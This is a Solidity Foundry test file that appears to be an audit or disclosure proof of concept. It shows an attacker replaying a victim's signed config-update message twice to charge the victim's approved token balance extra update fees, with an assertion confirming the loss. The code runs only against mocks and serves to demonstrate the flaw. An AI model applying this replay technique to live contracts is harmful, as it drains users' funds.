// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract Exploit_391_L02_r1 is ExhibitHarness {
    uint256 constant COST = 100 ether;

    function exploit() internal override {
        uint256 victimPk = 0xB0B;
        address victim = vm.addr(victimPk);
        address attacker = vm.addr(0xBAD);

        // Admin configures the payment token and update fee.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        // Victim funds their wallet and approves the protocol for normal fee payments.
        mockToken.mint(victim, 1000 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Register watched addresses before any protocol fee transfer.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 initialVictimBal = mockToken.balanceOf(victim);

        // Victim creates an agent with a private worker; deployment status becomes Pickup.
        string memory base64Proposal = "proposal";
        string memory serverURL = "server";
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId, base64Proposal, workerAddress, serverURL, address(mockToken)
        );

        // Victim signs an update-config message.
        string memory updatedConfig = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, updatedConfig, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Victim submits the signed update normally (first fee).
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, updatedConfig, sig
        );

        // Worker submits proof; status becomes GeneratedProof.
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof-1");

        // Attacker replays the same signature; status resets to Pickup and victim pays again.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, updatedConfig, sig
        );

        // Worker can submit proof again because status was reset to Pickup.
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof-2");

        // Attacker replays again, draining another update fee.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, updatedConfig, sig
        );

        // Victim paid once normally and twice via replay.
        assertEq(
            mockToken.balanceOf(victim),
            initialVictimBal - 3 * COST,
            "victim was not charged by signature replays"
        );

        _impact("token_decimals", 18);
        _impact("sig_replay", 1);
        _impact("cond_victim_signature", 1);
    }
}
